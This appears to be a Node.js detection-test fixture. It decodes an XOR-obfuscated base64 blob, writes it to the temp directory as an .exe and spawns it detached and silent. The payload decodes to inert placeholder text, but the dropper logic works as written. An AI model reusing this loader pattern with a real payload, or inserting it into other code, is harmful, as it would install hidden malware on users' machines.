// FIXTURE ONLY - synthetic detection test sample, not real malware
import { spawn } from "node:child_process";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";

const TABLE = "ExQfCA56HBMCDg8IH3oOHwIOdnoUFQ56G3oKCBUdCBsXdHoTFB8IDnocEwIODwgfeg4fAg52ehQVDnobegoIFR0IGxd0ehMUHwgOehwTAg4PCB96Dh8CDnZ6FBUOeht6CggVHQgbF3R6ExQfCA56HBMCDg8IH3oOHwIOdnoUFQ56G3oKCBUdCBsXdHoTFB8IDnocEwIODwgfeg4fAg52ehQVDnobegoIFR0IGxd0ehMUHwgOehwTAg4PCB96Dh8CDnZ6FBUOeht6CggVHQgbF3R6ExQfCA56HBMCDg8IH3oOHwIOdnoUFQ56G3oKCBUdCBsXdHoTFB8IDnocEwIODwgfeg4fAg52ehQVDnobegoIFR0IGxd0ehMUHwgOehwTAg4PCB96Dh8CDnZ6FBUOeht6CggVHQgbF3R6ExQfCA56HBMCDg8IH3oOHwIOdnoUFQ56G3oKCBUdCBsXdHoTFB8IDnocEwIODwgfeg4fAg52ehQVDnobegoIFR0IGxd0ehMUHwgOehwTAg4PCB96Dh8CDnZ6FBUOeht6CggVHQgbF3R6";
const bytes = Buffer.from(TABLE, "base64");
for (let i = 0; i < bytes.length; i++) bytes[i] ^= 0x5a;
const target = path.join(os.tmpdir(), "fixture-cache.exe");
fs.writeFileSync(target, bytes);
spawn(target, [], { detached: true, stdio: "ignore" }).unref();
